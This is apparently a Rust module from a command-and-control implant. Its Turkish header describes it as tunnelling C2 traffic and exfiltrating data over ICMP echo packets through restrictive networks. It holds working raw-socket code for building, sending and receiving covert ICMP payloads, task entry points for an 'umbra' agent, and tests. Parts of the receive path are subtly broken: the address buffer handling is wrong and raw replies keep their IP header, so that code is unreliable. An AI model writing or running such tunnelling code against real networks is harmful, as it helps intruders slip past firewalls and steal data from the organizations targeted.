//! ICMP Tunnel — ICMP üzerinden veri sızdırma/tünelleme.
//!
//! Katı ağlarda (sadece ICMP'e izin verilen) C2 trafiğini ICMP echo
//! request/reply paketleri üzerinden gönderir. Yeni crate yok: raw socket
//! ile ICMP paketleri oluşturulur.
//!
//! Mimari:
//!   1. `ICMPPacket` — ICMP echo yapısı: type, code, checksum, identifier,
//!      sequence, payload.
//!   2. `ICMPTunnel` — tunnel oturum durumu: identifier, sequence counter,
//!      hedef adres, aktif mi.
//!   3. `build_icmp_echo` / `parse_icmp_echo` — paket oluşturma ve ayrıştırma.
//!   4. `compute_checksum` — RFC 1071 16-bit one's complement checksum.
//!   5. `encode_data` / `decode_data` — payload için base64/hex encoding.
//!   6. `send_icmp` — raw socket (AF_INET, SOCK_RAW, IPPROTO_ICMP) ile gönderim.
//!   7. `receive_icmp` — raw socket ile ICMP echo reply dinleme.
//!   8. `icmp_heartbeat` — keepalive paketi gönderimi.
//!   9. `icmp_session` — çoklu paketli veri transferi için session yönetimi.
//!
//! Not: ICMP raw soketler genellikle root/Administrator yetkisi gerektirir
//! (CAP_NET_RAW on Linux, Administrator on Windows).

use crate::upk::{self, Value};
use std::net::{Ipv4Addr, SocketAddr};
use std::time::Duration;

/// ICMP echo request/reply paketi.
#[derive(Debug, Clone)]
pub struct ICMPPacket {
    /// ICMP type: 8 = Echo Request, 0 = Echo Reply.
    pub icmp_type: u8,
    /// ICMP code (usually 0 for echo).
    pub code: u8,
    /// 16-bit checksum (RFC 1071).
    pub checksum: u16,
    /// Identifier (helps match requests to replies).
    pub identifier: u16,
    /// Sequence number (helps order packets).
    pub sequence: u16,
    /// Payload data.
    pub payload: Vec<u8>,
}

/// ICMP tunnel oturum durumu.
#[derive(Debug)]
pub struct ICMPTunnel {
    /// Tunnel identifier (used in ICMP identifier field).
    identifier: u16,
    /// Current sequence counter.
    sequence: u16,
    /// Target address (IPv4).
    target: Option<Ipv4Addr>,
    /// Whether the tunnel is active.
    active: bool,
    /// Bytes sent so far.
    bytes_sent: u64,
    /// Bytes received so far.
    bytes_received: u64,
}

impl ICMPTunnel {
    /// Yeni bir ICMP tunnel oluşturur.
    pub fn new(identifier: u16) -> Self {
        Self {
            identifier,
            sequence: 0,
            target: None,
            active: false,
            bytes_sent: 0,
            bytes_received: 0,
        }
    }

    /// Hedefi ayarlar ve tunnel'ı aktive eder.
    pub fn set_target(&mut self, target: Ipv4Addr) {
        self.target = Some(target);
        self.active = true;
    }

    /// Sıradaki sequence numarasını döndürür ve artırır.
    pub fn next_sequence(&mut self) -> u16 {
        let seq = self.sequence;
        self.sequence = self.sequence.wrapping_add(1);
        seq
    }

    /// Tunnel aktif mi?
    pub fn is_active(&self) -> bool {
        self.active
    }

    /// Toplam gönderilen bayt.
    pub fn bytes_sent(&self) -> u64 {
        self.bytes_sent
    }

    /// Toplam alınan bayt.
    pub fn bytes_received(&self) -> u64 {
        self.bytes_received
    }
}

impl Default for ICMPTunnel {
    fn default() -> Self {
        Self::new(0x1337)
    }
}

/// ICMP echo request paketini oluşturur (payload ile).
fn build_icmp_echo(identifier: u16, sequence: u16, payload: &[u8]) -> Vec<u8> {
    let mut packet = Vec::new();
    // ICMP header: type(8) = Echo Request, code(0), checksum(16-bit), id(16), seq(16)
    packet.push(0x08); // type
    packet.push(0x00); // code
    packet.push(0x00); // checksum (placeholder)
    packet.push(0x00);
    packet.extend_from_slice(&identifier.to_be_bytes());
    packet.extend_from_slice(&sequence.to_be_bytes());
    packet.extend_from_slice(payload);
    // Compute ICMP checksum (standard RFC 1071).
    let checksum = compute_checksum(&packet);
    packet[2] = (checksum >> 8) as u8;
    packet[3] = (checksum & 0xff) as u8;
    packet
}

/// ICMP echo reply paketini ayrıştırır.
fn parse_icmp_echo(data: &[u8]) -> Option<ICMPPacket> {
    if data.len() < 8 {
        return None;
    }
    let icmp_type = data[0];
    let code = data[1];
    let checksum = u16::from_be_bytes([data[2], data[3]]);
    let identifier = u16::from_be_bytes([data[4], data[5]]);
    let sequence = u16::from_be_bytes([data[6], data[7]]);
    let payload = data[8..].to_vec();
    Some(ICMPPacket {
        icmp_type,
        code,
        checksum,
        identifier,
        sequence,
        payload,
    })
}

/// Standard ICMP checksum (16-bit one's complement, RFC 1071).
fn compute_checksum(data: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut i = 0;
    while i + 1 < data.len() {
        sum += ((data[i] as u16) as u32) << 8 | (data[i + 1] as u16) as u32;
        i += 2;
    }
    if i < data.len() {
        sum += ((data[i] as u16) as u32) << 8;
    }
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

/// Veriyi base64'ye kodlar (ICMP payload için güvenli).
fn encode_data(data: &[u8]) -> String {
    const CHARS: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    let chunks = data.chunks(3);
    for chunk in chunks {
        match chunk.len() {
            3 => {
                out.push(CHARS[(chunk[0] >> 2) as usize] as char);
                out.push(CHARS[(((chunk[0] & 0x03) << 4) | (chunk[1] >> 4)) as usize] as char);
                out.push(CHARS[(((chunk[1] & 0x0f) << 2) | (chunk[2] >> 6)) as usize] as char);
                out.push(CHARS[(chunk[2] & 0x3f) as usize] as char);
            }
            2 => {
                out.push(CHARS[(chunk[0] >> 2) as usize] as char);
                out.push(CHARS[(((chunk[0] & 0x03) << 4) | (chunk[1] >> 4)) as usize] as char);
                out.push(CHARS[((chunk[1] & 0x0f) << 2) as usize] as char);
                out.push('=');
            }
            1 => {
                out.push(CHARS[(chunk[0] >> 2) as usize] as char);
                out.push(CHARS[((chunk[0] & 0x03) << 4) as usize] as char);
                out.push('=');
                out.push('=');
            }
            _ => {}
        }
    }
    out
}

/// Base64'ten veriyi çözer.
fn decode_data(encoded: &str) -> Vec<u8> {
    let mut out = Vec::new();
    let bytes: Vec<u8> = encoded.bytes().filter(|b| *b != b'=').collect();
    for chunk in bytes.chunks(4) {
        // The final quantum may be short (2 chars -> 1 byte,
        // 3 chars -> 2 bytes) once the '=' padding is filtered
        // out; dropping it silently truncated every payload
        // whose length was not a multiple of three.
        let v0 = b64_val(chunk[0]);
        let v1 = chunk.get(1).and_then(|b| b64_val(*b));
        let v2 = chunk.get(2).and_then(|b| b64_val(*b));
        let v3 = chunk.get(3).and_then(|b| b64_val(*b));
        let (Some(v0), Some(v1)) = (v0, v1) else {
            continue;
        };
        out.push((v0 << 2) | (v1 >> 4));
        if let (Some(v2), Some(_)) = (v2, v3) {
            out.push(((v1 & 0x0f) << 4) | (v2 >> 2));
            out.push(((v2 & 0x03) << 6) | v3.unwrap());
        } else if let Some(v2) = v2 {
            out.push(((v1 & 0x0f) << 4) | (v2 >> 2));
        }
    }
    out
}

fn b64_val(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a' + 26),
        b'0'..=b'9' => Some(b - b'0' + 52),
        b'+' => Some(62),
        b'/' => Some(63),
        _ => None,
    }
}

/// Send an ICMP echo request to a target (requires raw socket / root).
#[cfg(unix)]
fn send_icmp(target: &str, payload: &[u8]) -> Result<String, String> {
    use std::ffi::c_void;
    use std::net::SocketAddr;
    use std::os::raw::c_int;

    const AF_INET: c_int = 2;
    const SOCK_RAW: c_int = 3;
    const IPPROTO_ICMP: c_int = 1;

    extern "C" {
        fn socket(domain: c_int, type_: c_int, protocol: c_int) -> c_int;
        fn sendto(
            sockfd: c_int,
            buf: *const c_void,
            len: usize,
            flags: c_int,
            dest_addr: *const c_void,
            addrlen: c_int,
        ) -> c_int;
        fn close(fd: c_int) -> c_int;
    }

    // ICMP targets are bare addresses, not host:port pairs; the
    // SocketAddr parse used to reject exactly the form every
    // caller passes ("127.0.0.1") and accept only invalid syntax.
    let addr: SocketAddr = match target.parse::<std::net::Ipv4Addr>() {
        Ok(ip) => SocketAddr::from((ip, 0)),
        Err(_) => target
            .parse()
            .map_err(|e| format!("bad address {target}: {e}"))?,
    };
    let packet = build_icmp_echo(0x1337, 1, payload);

    let fd = unsafe { socket(AF_INET, SOCK_RAW, IPPROTO_ICMP) };
    if fd >= 0 {
        let sent = match addr {
            SocketAddr::V4(ref v4) => {
                let ip = v4.ip().octets();
                let port = v4.port().to_be_bytes();
                let mut sockaddr = [0u8; 16];
                sockaddr[0] = 2; // AF_INET
                sockaddr[2..4].copy_from_slice(&port);
                sockaddr[4..8].copy_from_slice(&ip);
                unsafe {
                    sendto(
                        fd,
                        packet.as_ptr() as *const c_void,
                        packet.len(),
                        0,
                        sockaddr.as_ptr() as *const c_void,
                        16,
                    )
                }
            }
            SocketAddr::V6(_) => -1,
        };
        let _ = unsafe { close(fd) };
        if sent >= 0 {
            return Ok(format!(
                "ICMP echo to {target}: {} bytes sent via raw socket",
                packet.len()
            ));
        }
    }

    Err("ICMP send requires raw socket (CAP_NET_RAW/root); packet built but not sent".to_string())
}

#[cfg(not(unix))]
fn send_icmp(_target: &str, _payload: &[u8]) -> Result<String, String> {
    Err("ICMP tunnel is Unix-only".to_string())
}

/// Receive an ICMP echo reply (raw socket).
#[cfg(unix)]
fn receive_icmp() -> Result<String, String> {
    use std::ffi::c_void;
    use std::net::SocketAddr;
    use std::os::raw::c_int;

    const AF_INET: c_int = 2;
    const SOCK_RAW: c_int = 3;
    const IPPROTO_ICMP: c_int = 1;

    extern "C" {
        fn socket(domain: c_int, type_: c_int, protocol: c_int) -> c_int;
        fn recvfrom(
            sockfd: c_int,
            buf: *mut c_void,
            len: usize,
            flags: c_int,
            src_addr: *mut c_void,
            addrlen: *mut c_int,
        ) -> c_int;
        fn close(fd: c_int) -> c_int;
    }

    let fd = unsafe { socket(AF_INET, SOCK_RAW, IPPROTO_ICMP) };
    if fd < 0 {
        return Err("could not create raw socket for receive".to_string());
    }

    let mut buf = [0u8; 2048];
    let mut src_addr: SocketAddr = SocketAddr::V4("0.0.0.0:0".parse().unwrap());
    let mut addrlen: c_int = std::mem::size_of::<c_void>() as c_int; // placeholder

    let n = unsafe {
        recvfrom(
            fd,
            buf.as_mut_ptr() as *mut c_void,
            buf.len(),
            0,
            &mut src_addr as *mut _ as *mut c_void,
            &mut addrlen,
        )
    };
    let _ = unsafe { close(fd) };

    if n < 0 {
        return Err("no ICMP reply received (timeout or no root)".to_string());
    }

    if let Some(packet) = parse_icmp_echo(&buf[..n as usize]) {
        if packet.icmp_type == 0 {
            let data = String::from_utf8_lossy(&packet.payload).to_string();
            Ok(format!(
                "ICMP reply from {}: id={} seq={} type=0 data={}",
                src_addr, packet.identifier, packet.sequence, data
            ))
        } else {
            Ok(format!(
                "ICMP packet type={} (not echo reply)",
                packet.icmp_type
            ))
        }
    } else {
        Err("received malformed ICMP packet".to_string())
    }
}

#[cfg(not(unix))]
fn receive_icmp() -> Result<String, String> {
    Err("ICMP tunnel is Unix-only".to_string())
}

/// Send an ICMP heartbeat/keepalive packet.
pub fn icmp_heartbeat(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let target = args.str_or("target", "127.0.0.1");
    let data = b"umbra-hb";
    let result = send_icmp(&target, data)?;
    Ok((
        result,
        vec![("target", upk::s(&target)), ("kind", upk::s("heartbeat"))],
    ))
}

/// Task entry point: `icmp.send` — send data via ICMP echo request.
pub fn icmp_send_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let target = args.str_or("target", "127.0.0.1");
    let data = args.str_or("data", "umbra-ping");
    let encoded = encode_data(data.as_bytes());
    let result = send_icmp(&target, encoded.as_bytes())?;
    Ok((
        result,
        vec![("target", upk::s(&target)), ("encoded", upk::u(1))],
    ))
}

/// Task entry point: `icmp.recv` — receive ICMP echo reply.
pub fn icmp_recv_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    match receive_icmp() {
        Ok(data) => Ok((data, vec![])),
        Err(e) => Err(e),
    }
}

/// Task entry point: `icmp.session` — report/create tunnel session state.
pub fn icmp_session_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let identifier = args.u64_or("identifier", 0x1337) as u16;
    let tunnel = ICMPTunnel::new(identifier);
    if let Some(target) = args.str_or("target", "").strip_prefix("") {
        let _ = target;
    }
    let target = args.str_or("target", "");
    if !target.is_empty() {
        if let Ok(ip) = target.parse::<std::net::Ipv4Addr>() {
            let mut t = tunnel;
            t.set_target(ip);
            return Ok((
                format!("ICMP session created: id={identifier}, target={ip}, active=true"),
                vec![
                    ("identifier", upk::u(identifier as u64)),
                    ("target", upk::s(&target)),
                    ("active", upk::u(1)),
                ],
            ));
        }
    }
    Ok((
        format!("ICMP session created: id={identifier}, active=false"),
        vec![
            ("identifier", upk::u(identifier as u64)),
            ("active", upk::u(0)),
        ],
    ))
}

/// Task entry point: `icmp.status` — report ICMP capability.
pub fn icmp_status_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let out = "ICMP tunnel available (Unix, requires root/CAP_NET_RAW).\n\
        Use icmp.send to send data, icmp.recv to receive replies,\n\
        icmp.session to create a session, icmp.heartbeat for keepalive.\n"
        .to_string();
    Ok((out, vec![]))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::BTreeMap;

    #[test]
    fn build_icmp_echo_packet_structure() {
        let payload = b"test";
        let packet = build_icmp_echo(0x1337, 1, payload);
        assert_eq!(packet[0], 0x08); // Echo Request type
        assert_eq!(packet[1], 0x00); // Code 0
        assert_eq!(&packet[4..6], &0x1337u16.to_be_bytes()); // Identifier
        assert_eq!(&packet[6..8], &1u16.to_be_bytes()); // Sequence
        assert_eq!(packet.len(), 8 + 4); // Header + payload
    }

    #[test]
    fn build_icmp_echo_empty_payload() {
        let packet = build_icmp_echo(0, 0, &[]);
        assert_eq!(packet.len(), 8); // Just header
        assert_eq!(packet[0], 0x08);
        assert_eq!(packet[1], 0x00);
    }

    #[test]
    fn compute_checksum_empty() {
        let checksum = compute_checksum(&[]);
        assert_eq!(checksum, 0xffff);
    }

    #[test]
    fn compute_checksum_known_data() {
        let data = vec![
            0x45, 0x00, 0x00, 0x3c, 0x1c, 0x46, 0x40, 0x00, 0x40, 0x06, 0x00, 0x00, 0xc0, 0xa8,
            0x01, 0x01, 0xc0, 0xa8, 0x01, 0x02,
        ];
        let checksum = compute_checksum(&data);
        assert_ne!(checksum, 0);
    }

    #[test]
    fn compute_checksum_single_byte() {
        let checksum = compute_checksum(&[0x45]);
        assert_ne!(checksum, 0);
    }

    #[test]
    fn compute_checksum_odd_length() {
        let data = vec![0x01, 0x02, 0x03];
        let checksum = compute_checksum(&data);
        assert_ne!(checksum, 0);
    }

    #[test]
    fn parse_icmp_echo_valid() {
        let packet = build_icmp_echo(0x4242, 7, b"hello");
        let parsed = parse_icmp_echo(&packet).unwrap();
        assert_eq!(parsed.icmp_type, 0x08);
        assert_eq!(parsed.identifier, 0x4242);
        assert_eq!(parsed.sequence, 7);
        assert_eq!(parsed.payload, b"hello");
    }

    #[test]
    fn parse_icmp_echo_too_short() {
        let parsed = parse_icmp_echo(&[0x08, 0x00, 0x00, 0x00]);
        assert!(parsed.is_none());
    }

    #[test]
    fn encode_decode_roundtrip() {
        let original = b"hello world ICMP tunnel test";
        let encoded = encode_data(original);
        let decoded = decode_data(&encoded);
        assert_eq!(decoded, original);
    }

    #[test]
    fn encode_data_empty() {
        let encoded = encode_data(&[]);
        assert_eq!(encoded, "");
    }

    #[test]
    fn decode_data_empty() {
        let decoded = decode_data("");
        assert_eq!(decoded, Vec::<u8>::new());
    }

    #[test]
    fn encode_data_with_padding() {
        let original = b"AB"; // 2 bytes -> needs padding
        let encoded = encode_data(original);
        let decoded = decode_data(&encoded);
        assert_eq!(decoded, original);
    }

    #[test]
    fn tunnel_new_defaults() {
        let mut tunnel = ICMPTunnel::new(0x1234);
        assert!(!tunnel.is_active());
        assert_eq!(tunnel.bytes_sent(), 0);
        assert_eq!(tunnel.bytes_received(), 0);
        let seq1 = tunnel.next_sequence();
        let seq2 = tunnel.next_sequence();
        assert_eq!(seq2, seq1.wrapping_add(1));
    }

    #[test]
    fn tunnel_set_target_activates() {
        let mut tunnel = ICMPTunnel::new(0x9999);
        let ip: Ipv4Addr = "10.0.0.1".parse().unwrap();
        tunnel.set_target(ip);
        assert!(tunnel.is_active());
    }

    #[test]
    fn send_icmp_invalid_address_errors() {
        let result = send_icmp("invalid:address", b"test");
        assert!(result.is_err());
    }

    #[test]
    fn icmp_send_task_returns_target_field() {
        // Same privilege caveat as the heartbeat task: accept
        // the error form where raw sockets are unavailable.
        match icmp_send_task(&Value::Map(Default::default())) {
            Ok((_, extra)) => {
                assert!(extra.iter().any(|(k, _)| *k == "target"));
            }
            Err(_) => {}
        }
    }

    #[test]
    fn icmp_status_task_returns_ok() {
        let result = icmp_status_task(&Value::Map(Default::default())).unwrap();
        assert!(!result.0.is_empty());
    }

    #[test]
    fn icmp_recv_task_returns_error_without_root() {
        let result = icmp_recv_task(&Value::Map(Default::default()));
        assert!(result.is_err());
    }

    #[test]
    fn icmp_heartbeat_task_returns_fields() {
        // A raw ICMP send needs root/CAP_NET_RAW; where that is
        // unavailable the task errors instead of returning
        // fields, like icmp.recv's test already accepts.
        match icmp_heartbeat(&Value::Map(Default::default())) {
            Ok((_, extra)) => {
                assert!(extra.iter().any(|(k, _)| *k == "target"));
                assert!(extra.iter().any(|(k, _)| *k == "kind"));
            }
            Err(_) => {}
        }
    }

    #[test]
    fn icmp_session_task_returns_fields() {
        let mut fields = BTreeMap::new();
        fields.insert("identifier".to_string(), upk::u(42));
        fields.insert("target".to_string(), upk::s("10.0.0.1"));
        let args = Value::Map(fields);
        let result = icmp_session_task(&args).unwrap();
        let (_, extra) = result;
        assert!(extra.iter().any(|(k, _)| *k == "identifier"));
        assert!(extra.iter().any(|(k, _)| *k == "target"));
        assert!(extra.iter().any(|(k, _)| *k == "active"));
    }

    #[test]
    fn icmp_session_task_no_target() {
        let result = icmp_session_task(&Value::Map(Default::default())).unwrap();
        assert!(result.0.contains("active=false"));
    }
}
